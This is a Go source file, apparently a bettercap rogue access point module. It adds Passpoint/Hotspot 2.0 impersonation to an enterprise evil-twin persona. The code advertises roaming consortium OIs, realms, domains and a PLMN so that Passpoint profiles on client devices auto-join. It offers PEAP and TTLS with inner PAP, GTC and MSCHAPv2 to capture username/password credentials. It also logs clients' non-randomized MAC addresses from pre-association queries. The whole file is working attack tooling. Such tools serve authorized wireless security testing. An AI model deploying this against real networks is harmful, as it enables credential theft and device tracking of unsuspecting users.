package rogue

import (
	"encoding/binary"
	"net"

	"github.com/bettercap/bettercap/v2/packets"

	"github.com/gopacket/gopacket/layers"
)

// Passpoint "lite" (802.11u interworking / Hotspot 2.0): the enterprise
// persona advertises interworking support (extended capability, interworking
// element, roaming consortium OIs, HS2.0 indication) and pre-association GAS
// queries are answered with a minimal ANQP responder. Passpoint profiles
// (Android Passpoint, OpenRoaming, eduroam, carrier offload) auto-join when
// the advertised OIs/realms/domains match their credentials; clients without
// a match (Windows, Linux wpa_supplicant) still send the query itself, which
// leaks their global (non-randomized) MAC address before any association.
//
// Wire formats follow hostapd (src/ap/gas_serv.c, src/ap/hs20.c) and are
// validated against the wpa_supplicant parsers (wpa_supplicant/interworking.c).

// ANQP information IDs (802.11u).
const (
	anqpInfoIDCapabilityList    = 257
	anqpInfoIDRoamingConsortium = 261
	anqpInfoIDNAIRealm          = 263
	anqpInfoID3GPP              = 264
	anqpInfoIDDomainName        = 268
)

// NAI realm authentication parameters (802.11u authentication parameter
// subfield IDs); the EAP method types are the ones of enterprise.go. The
// inner methods are advertised explicitly so Passpoint matchers accept
// username/password credentials (wpa_supplicant nai_realm_cred_username).
const (
	eapTypeTTLS = 21

	naiAuthNonEAPInner  = 2 // non-EAP inner auth type (1=PAP 2=CHAP 3=MSCHAP 4=MSCHAPV2)
	naiAuthInnerEAP     = 3 // inner auth EAP method type
	naiInnerNonEAPPAP   = 1
	naiInnerNonEAPMSCv2 = 4
)

// anqpElement frames an ANQP element body as [info id le16][length le16][body].
func anqpElement(infoID uint16, body []byte) []byte {
	out := make([]byte, 0, 4+len(body))
	out = binary.LittleEndian.AppendUint16(out, infoID)
	out = binary.LittleEndian.AppendUint16(out, uint16(len(body)))
	return append(out, body...)
}

// anqpCapabilityListBody returns the ANQP Capability List body: the info IDs
// this responder answers.
func (ap *RogueAP) anqpCapabilityListBody() []byte {
	ids := []uint16{anqpInfoIDCapabilityList, anqpInfoIDRoamingConsortium, anqpInfoIDNAIRealm}
	if ap.cfg.PasspointMCCMNC != "" {
		ids = append(ids, anqpInfoID3GPP)
	}
	ids = append(ids, anqpInfoIDDomainName)
	out := make([]byte, 0, len(ids)*2)
	for _, id := range ids {
		out = binary.LittleEndian.AppendUint16(out, id)
	}
	return out
}

// anqpRoamingConsortiumBody returns the ANQP Roaming Consortium body: a set
// of [length][OI] duples (no count byte, unlike the beacon element - see
// hostapd anqp_add_roaming_consortium).
func anqpRoamingConsortiumBody(ois [][]byte) []byte {
	var out []byte
	for _, oi := range ois {
		out = append(out, byte(len(oi)))
		out = append(out, oi...)
	}
	return out
}

// anqpEAPMethod returns one NAI Realm EAP Method subfield: [length][method
// type][auth param count][auth params as [id][len][value]].
func anqpEAPMethod(method byte, authParamID byte, authParamValue byte) []byte {
	return []byte{5, method, 1, authParamID, 1, authParamValue}
}

// anqpNAIRealmBody returns the ANQP NAI Realm body: a realm count followed by
// one [data length le16][encoding][realm length][realm][eap count][methods]
// tuple per realm. Every realm advertises PEAP with inner MSCHAPv2/GTC and
// TTLS with inner PAP/MSCHAPv2, the combinations Passpoint matchers accept
// for username/password credentials (wpa_supplicant nai_realm_cred_username).
func anqpNAIRealmBody(realms []string) []byte {
	out := make([]byte, 0, 32)
	out = binary.LittleEndian.AppendUint16(out, uint16(len(realms)))
	for _, realm := range realms {
		methods := [][]byte{
			anqpEAPMethod(eapTypePEAP, naiAuthInnerEAP, eapTypeMSCHAPv2),
			anqpEAPMethod(eapTypePEAP, naiAuthInnerEAP, eapTypeGTC),
			anqpEAPMethod(eapTypeTTLS, naiAuthNonEAPInner, naiInnerNonEAPPAP),
			anqpEAPMethod(eapTypeTTLS, naiAuthNonEAPInner, naiInnerNonEAPMSCv2),
		}
		// encoding(1) + realm length(1) + realm + eap count(1) + methods
		dataLen := 1 + 1 + len(realm) + 1
		for _, m := range methods {
			dataLen += len(m)
		}
		out = binary.LittleEndian.AppendUint16(out, uint16(dataLen))
		out = append(out, 0) // encoding 0: RFC 4282 UTF-8
		out = append(out, byte(len(realm)))
		out = append(out, realm...)
		out = append(out, byte(len(methods)))
		for _, m := range methods {
			out = append(out, m...)
		}
	}
	return out
}

// anqp3GPPBody returns the ANQP 3GPP Cellular Network body for the given
// MCC+MNC (5 or 6 digits): GUD version 0, one PLMN list information element
// with the single PLMN. The PLMN nibble encoding follows 3GPP TS 24.008 (as
// matched by wpa_supplicant plmn_id_match): byte0 = MCC1|MCC2<<4, byte1 =
// MCC3|MNC3<<4 (MNC3 = 0xf for a 2 digit MNC), byte2 = MNC1|MNC2<<4.
func anqp3GPPBody(mccmnc string) []byte {
	digit := func(i int) byte { return mccmnc[i] - '0' }
	mnc3 := byte(0x0f)
	if len(mccmnc) == 6 {
		mnc3 = digit(5)
	}
	plmn := []byte{digit(0) | digit(1)<<4, digit(2) | mnc3<<4, digit(3) | digit(4)<<4}
	body := []byte{
		0,       // GUD version
		6,       // user data header length: iei(1) + len(1) + count(1) + plmn(3)
		0, 4, 1, // PLMN list IE: 1 PLMN
	}
	return append(body, plmn...)
}

// anqpDomainNameBody returns the ANQP Domain Name body: a sequence of
// [length][domain] duples (matched by wpa_supplicant domain_name_list_contains).
func anqpDomainNameBody(domains []string) []byte {
	var out []byte
	for _, domain := range domains {
		out = append(out, byte(len(domain)))
		out = append(out, domain...)
	}
	return out
}

// anqpResponse builds the ANQP payload answering the requested info IDs, each
// at most once, in request order; unknown or unconfigured IDs are skipped.
func (ap *RogueAP) anqpResponse(infoIDs []uint16) []byte {
	var out []byte
	seen := make(map[uint16]bool)
	for _, id := range infoIDs {
		if seen[id] {
			continue
		}
		seen[id] = true
		var body []byte
		switch id {
		case anqpInfoIDCapabilityList:
			body = ap.anqpCapabilityListBody()
		case anqpInfoIDRoamingConsortium:
			if len(ap.cfg.PasspointOIs) > 0 {
				body = anqpRoamingConsortiumBody(ap.cfg.PasspointOIs)
			}
		case anqpInfoIDNAIRealm:
			if len(ap.cfg.PasspointRealms) > 0 {
				body = anqpNAIRealmBody(ap.cfg.PasspointRealms)
			}
		case anqpInfoID3GPP:
			if ap.cfg.PasspointMCCMNC != "" {
				body = anqp3GPPBody(ap.cfg.PasspointMCCMNC)
			}
		case anqpInfoIDDomainName:
			if len(ap.cfg.PasspointDomains) > 0 {
				body = anqpDomainNameBody(ap.cfg.PasspointDomains)
			}
		}
		if body != nil {
			out = append(out, anqpElement(id, body)...)
		}
	}
	return out
}

// handleGASInitialRequest answers a GAS Initial Request (802.11u public
// action frame): the query itself is reported (the client leaks its global
// MAC pre-association here), then the requested ANQP elements are returned in
// a single GAS Initial Response (no GAS comeback: the answer always fits).
func (ap *RogueAP) handleGASInitialRequest(from net.HardwareAddr, body []byte) {
	dialogToken, infoIDs, ok := packets.ParseDot11GASInitialRequest(body)
	if !ok {
		return
	}
	ap.debug("GAS initial request from %s (info ids %v)", from, infoIDs)
	if ap.cfg.OnPasspointQuery != nil {
		ap.cfg.OnPasspointQuery(from, infoIDs)
	}
	if err := ap.send(packets.NewDot11GASInitialResponse(from, ap.cfg.BSSID, dialogToken,
		ap.anqpResponse(infoIDs), ap.nextSeq())); err != nil {
		ap.debug("could not send GAS initial response: %v", err)
	}
}

// passpointFor returns true when the given SSID gets the Passpoint
// advertisement: interworking selection requires an RSNE with 802.1X, so only
// the enterprise persona carries it.
func (ap *RogueAP) passpointFor(ssid string) bool {
	return ap.cfg.Passpoint && ap.securityFor(ssid) == EncryptionWPA2Enterprise
}

// passpointIEs returns the interworking advertisement elements for beacons
// and probe responses of Passpoint personas: the interworking extended
// capability (bit 31), the Interworking element (access network type "free
// public" with internet), the Roaming Consortium element and the Hotspot 2.0
// indication (release 2).
func (ap *RogueAP) passpointIEs() []*layers.Dot11InformationElement {
	ies := []*layers.Dot11InformationElement{
		packets.Dot11Info(layers.Dot11InformationElementIDExtCapability, []byte{0, 0, 0, 0x80}),
		packets.Dot11Info(layers.Dot11InformationElementIDInterworking, []byte{0x13}),
	}
	if oi := passpointRoamingConsortiumBody(ap.cfg.PasspointOIs); oi != nil {
		ies = append(ies, packets.Dot11Info(layers.Dot11InformationElementIDRoamingConsortium, oi))
	}
	// Hotspot 2.0 indication (50:6F:9A:10): hotspot config byte 0x10 =
	// release 2 ((release-1)<<4, hostapd hostapd_eid_hs20_indication), DGAF
	// enabled, no ANQP domain id
	ies = append(ies, &layers.Dot11InformationElement{
		ID:     layers.Dot11InformationElementIDVendor,
		OUI:    []byte{0x50, 0x6f, 0x9a},
		Length: 2,
		Info:   []byte{0x10, 0x10},
	})
	return ies
}

// passpointRoamingConsortiumBody returns the Roaming Consortium element body
// for beacons/probe responses: [number of ANQP OIs][OI #1/#2 length nibbles]
// [OI #1][OI #2][OI #3] (hostapd hostapd_eid_roaming_consortium). At most
// three OIs fit the element; any extra ones are announced as ANQP-only.
func passpointRoamingConsortiumBody(ois [][]byte) []byte {
	if len(ois) == 0 {
		return nil
	}
	count := 0
	if len(ois) > 3 {
		count = len(ois) - 3
		if count > 255 {
			count = 255
		}
	}
	body := []byte{byte(count)}
	lens := byte(len(ois[0]))
	if len(ois) > 1 {
		lens |= byte(len(ois[1])) << 4
	}
	body = append(body, lens)
	for i, oi := range ois {
		if i == 3 {
			break
		}
		body = append(body, oi...)
	}
	return body
}
